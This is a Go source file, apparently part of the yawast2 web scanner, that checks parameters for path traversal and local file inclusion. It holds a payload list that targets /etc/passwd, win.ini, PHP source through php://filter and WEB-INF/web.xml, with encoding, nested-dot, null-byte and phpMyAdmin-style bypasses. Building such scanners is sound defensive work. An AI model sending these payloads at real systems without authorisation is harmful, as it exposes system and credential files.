// Package traversal detects path traversal and local file inclusion.
package traversal

import (
	"context"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Check{}) }

const rule = "inject.path-traversal"

// target is a file every system of a kind has, with a pattern only its
// content matches.
type target struct {
	os, file string
	re       *regexp.Regexp
}

var (
	passwd = target{"unix", "/etc/passwd", regexp.MustCompile(`root:[^:\n]*:0:0:`)}
	winini = target{"windows", `C:\Windows\win.ini`, inject.WinINI}
	// phpSource is index.php through php://filter, base64-encoded: "<?php".
	phpSource = target{"php", "index.php", regexp.MustCompile(`PD9waHA`)}
	// webXML is a Java application's deployment descriptor, which the
	// servlet container refuses to serve directly.
	webXML = target{"java", "/WEB-INF/web.xml", regexp.MustCompile(`<web-app[\s>]`)}
)

// payload replaces the parameter's value, or with keep follows it.
type payload struct {
	name, value string
	t           target
	keep        bool
}

const depth = 10 // ../ levels: more than any real web root needs

var payloads = []payload{
	{"relative", strings.Repeat("../", depth) + "etc/passwd", passwd, false},
	{"absolute", "/etc/passwd", passwd, false},
	{"nested-dots", strings.Repeat("....//", depth) + "etc/passwd", passwd, false},
	{"url-encoded", strings.Repeat("..%2f", depth) + "etc%2fpasswd", passwd, false},
	{"null-byte", strings.Repeat("../", depth) + "etc/passwd\x00.png", passwd, false},
	{"file-uri", "file:///etc/passwd", passwd, false},
	{"windows-relative", strings.Repeat(`..\`, depth) + `windows\win.ini`, winini, false},
	{"windows-forward", strings.Repeat("../", depth) + "windows/win.ini", winini, false},
	{"windows-absolute", `C:\Windows\win.ini`, winini, false},
	{"php-filter", "php://filter/convert.base64-encode/resource=index", phpSource, false},
	// The value itself, then a query's ? and the climb: an allow list that
	// checks only what comes before a ? (phpMyAdmin's target=,
	// CVE-2018-12613) passes it, and the include resolves the ../ from
	// there. The ? as sent, and encoded once for an app that decodes the
	// value again.
	{"allowed-page-query", "?/" + strings.Repeat("../", depth) + "etc/passwd", passwd, true},
	{"allowed-page-encoded-query", "%3f/" + strings.Repeat("../", depth) + "etc/passwd", passwd, true},
	// A Java application reads files within itself (getResourceAsStream,
	// getRealPath), where climbing above its root fails: the depth to
	// WEB-INF must be exact, so each is tried.
	{"java-root", "/WEB-INF/web.xml", webXML, false},
	{"java-root-relative", "WEB-INF/web.xml", webXML, false},
	{"java-relative-1", "../WEB-INF/web.xml", webXML, false},
	{"java-relative-2", "../../WEB-INF/web.xml", webXML, false},
	{"java-relative-3", "../../../WEB-INF/web.xml", webXML, false},
	{"java-relative-4", "../../../../WEB-INF/web.xml", webXML, false},
}

// Check tests each injection point for path traversal: values that name a
// file every system has (/etc/passwd, win.ini) by relative and absolute
// paths, with common filter bypasses (nested dots, encoded slashes, a null
// byte), and PHP's php://filter; on Java sites, the application's
// /WEB-INF/web.xml, from its root and one to four directories below it. A
// finding needs the file's content in the response, which the response to
// the original value does not have.
type Check struct{}

func (Check) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.path-traversal",
		Name: "Path traversal",
		Description: "Injects relative and absolute paths to /etc/passwd and win.ini (with filter bypasses), " +
			"php://filter, and on Java sites /WEB-INF/web.xml, and reports parameters whose responses contain the file.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates:     []engine.Escalation{engine.FormsEscalation},
		Tags:          []string{"injection", "traversal"},
		Rules:         []string{rule},
	}
}

func (Check) Run(ctx context.Context, env *engine.Env) error {
	skip := map[string]bool{}
	profile := stack.Of(env)
	for _, os := range []string{"unix", "windows"} {
		if ex, why := profile.Excludes(stack.OS, os); ex {
			skip[os] = true
			env.Note("skipped " + os + " path payloads, which cannot apply to this stack: " + why + "; --stack off sends them")
		}
	}
	if ex, _ := profile.Excludes(stack.Language, "php"); ex {
		skip["php"] = true
	}
	// Only where Java shows: six requests a parameter elsewhere for nothing.
	if !profile.Shows(stack.Language, "java") {
		skip["java"] = true
	}
	skipped := 0
	for ctx, p := range facts.EachPoint(ctx, env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if !env.AllowsPoint(p) {
			continue
		}
		// Only an input holding a file or a path, by its value or its name
		// (?q=lamp or ?id=5 can't be one): ten requests an input elsewhere,
		// for nothing.
		if !inject.LooksLikePath(p) {
			skipped++
			continue
		}
		if f := test(ctx, env, p, skip); f != nil {
			env.Emit(*f)
		}
	}
	if skipped > 0 {
		env.Log.Debug("inputs not holding a file or a path, not tested", "count", skipped)
	}
	return nil
}

func test(ctx context.Context, env *engine.Env, p inject.Point, skip map[string]bool) *finding.Finding {
	var base *httpx.Exchange
	for _, pl := range payloads {
		if skip[pl.t.os] {
			continue
		}
		if base == nil {
			req, err := p.Baseline(ctx)
			if err != nil {
				return nil
			}
			if base, err = env.HTTP.Do(req); err != nil {
				return nil
			}
		}
		if pl.t.re.Match(base.Body) {
			continue // the file's content is there anyway
		}
		value := pl.value
		if pl.keep {
			if p.Value == "" {
				continue
			}
			value = p.Value + pl.value
		}
		req, err := p.Build(ctx, value, inject.Replace)
		if err != nil {
			continue
		}
		if pl.t == webXML && p.Location == inject.LocQuery {
			// Slashes as written: the application decodes the parameter
			// either way, but a Tomcat RewriteValve copying the raw query
			// into the path would read "..%2F" as CVE-2025-55752 (which
			// apps.tomcat.rewrite reports) and refuses "../".
			req.URL.RawQuery = strings.ReplaceAll(req.URL.RawQuery, "%2F", "/")
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := pl.t.re.Find(ex.Body)
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = value
		ev.Highlight = string(m)
		ev.Data = map[string]string{"technique": pl.name, "file": pl.t.file}
		return &finding.Finding{
			RuleID: rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)},
			Evidence: ev,
		}
	}
	return nil
}
